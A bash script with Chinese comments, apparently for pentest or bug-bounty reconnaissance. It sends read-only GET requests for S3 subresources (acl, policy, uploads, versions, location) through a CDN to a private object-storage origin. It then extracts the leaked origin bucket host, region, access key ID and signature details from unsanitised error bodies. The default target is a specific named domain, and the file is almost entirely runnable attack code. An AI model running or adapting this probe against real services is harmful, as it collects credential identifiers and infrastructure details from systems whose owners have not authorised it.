#!/usr/bin/env bash
# Akamai/通用 CDN 回源 S3 兼容私有桶（华为云 OBS）→ 子资源请求错误体未脱敏，泄露源站桶名/区域/回源 AK ID/签名原文
# 用法: CDN=https://cdn.example.com ./akamai_obs_subresource_errleak.sh
# 只读 GET。必须直连边缘：curl --noproxy '*'（或 python trust_env=False），走代理会得到假阴性。

set -u
CDN="${CDN:-https://cdn.yubit.com}"
OUT="${OUT:-./obs_errleak}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
mkdir -p "$OUT"

# 0) 边缘指纹（可选）
echo "== [0] edge fingerprint"
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$CDN/" | sed -n '1,12p'

# 1) 多子资源探测：S3 兼容后端对子资源的签名校验失败回原生 XML
SUBS=(
  "?acl:b_acl.txt"
  "?policy:b_policy.txt"
  "?list-type=2&prefix=&delimiter=/:b_listv2.txt"
  "?uploads:b_uploads.txt"
  "?versions:b_versions.txt"
  "?location:b_location.txt"
)

HIT=0
for item in "${SUBS[@]}"; do
  q="${item%%:*}"; f="${item##*:}"
  echo "== [1] GET $CDN/$q"
  code=$(curl -sS -k --noproxy '*' -A "$UA" -H 'Connection: close' \
         -o "$OUT/$f" -w '%{http_code} %{content_type} %{size_download}' "$CDN/$q")
  echo "   -> $code"
  if grep -q 'SignatureDoesNotMatch\|<AWSAccessKeyId>' "$OUT/$f" 2>/dev/null; then
    HIT=$((HIT+1))
    echo "   [HIT] 原生 S3 错误体泄露"
  fi
  sleep 1
done

# 2) 情报提取
echo
echo "== [2] extracted intel"
if [ "$HIT" -gt 0 ]; then
  cat "$OUT"/b_*.txt 2>/dev/null | grep -oE 'host:[a-z0-9.-]+' | sort -u | sed 's/^/  origin-host: /'
  cat "$OUT"/b_*.txt 2>/dev/null | grep -oE '<AWSAccessKeyId>[^<]+' | sort -u | sed 's/^/  ak-id: /'
  cat "$OUT"/b_*.txt 2>/dev/null | grep -oE '20[0-9]{6}/[a-z]{2}-[a-z]+-[0-9]+/s3' | sort -u | sed 's/^/  sigv4-scope: /'
  cat "$OUT"/b_*.txt 2>/dev/null | grep -oE '<(Code|RequestId|HostId|SignatureProvided)>[^<]+' | sort -u | sed 's/^/  /'
else
  echo "  未命中：检查是否被 CDN 自定义错误页替换（看 content-type 是否 text/html）、"
  echo "  403 是否 0B（WAF 拦截）、或该子域是否并非对象存储回源。"
  exit 1
fi

# 3) 确认桶私有（只读，绝不做写/ACL 操作）
echo
echo "== [3] origin bucket privacy (manual: fill <origin-host> from above)"
echo "  curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\\n' 'https://<origin-host>/'"
echo "  403 AccessDenied => 桶私有，本轮只取定位锚点，停止深入。"

# 判据汇总
#  a) 403 + content-type: application/xml（非 text/html）
#  b) <Code>SignatureDoesNotMatch</Code> + <AWSAccessKeyId>
#  c) <CanonicalRequest> 内 host: 为 <bucket>.<region>.<cloud> 真实端点
# 三条同时成立 => 错误体未脱敏成立